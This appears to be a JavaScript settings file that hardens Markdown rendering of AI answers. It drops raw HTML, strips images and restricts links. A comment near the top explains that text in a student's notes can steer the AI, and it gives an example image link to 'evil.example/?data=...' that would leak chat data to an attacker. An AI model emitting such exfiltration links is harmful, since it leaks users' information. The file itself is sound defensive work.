// Safety settings for rendering AI answers as Markdown. Kept in a plain .js file so Node can test them.
//
// AI output is UNTRUSTED (it can be influenced by text inside a student's notes). So:
//  - skipHtml: raw HTML such as <script> or <iframe> is dropped, never rendered
//  - no images: a markdown image like ![x](https://evil.example/?data=...) would make the browser send a
//    request to the attacker's server, a known way to leak information out of a chat. Images are removed.
//  - links must be http(s) (react-markdown already blocks javascript: URLs) and open in a new tab safely
import remarkGfm from "remark-gfm";

export const markdownProps = {
  remarkPlugins: [remarkGfm], // tables, task lists, strikethrough
  skipHtml: true,
  disallowedElements: ["img"],
  unwrapDisallowed: true,
};

export function safeLinkProps(href) {
  const ok = typeof href === "string" && /^https?:\/\//i.test(href);
  return ok ? { href, target: "_blank", rel: "noopener noreferrer nofollow" } : {};
}
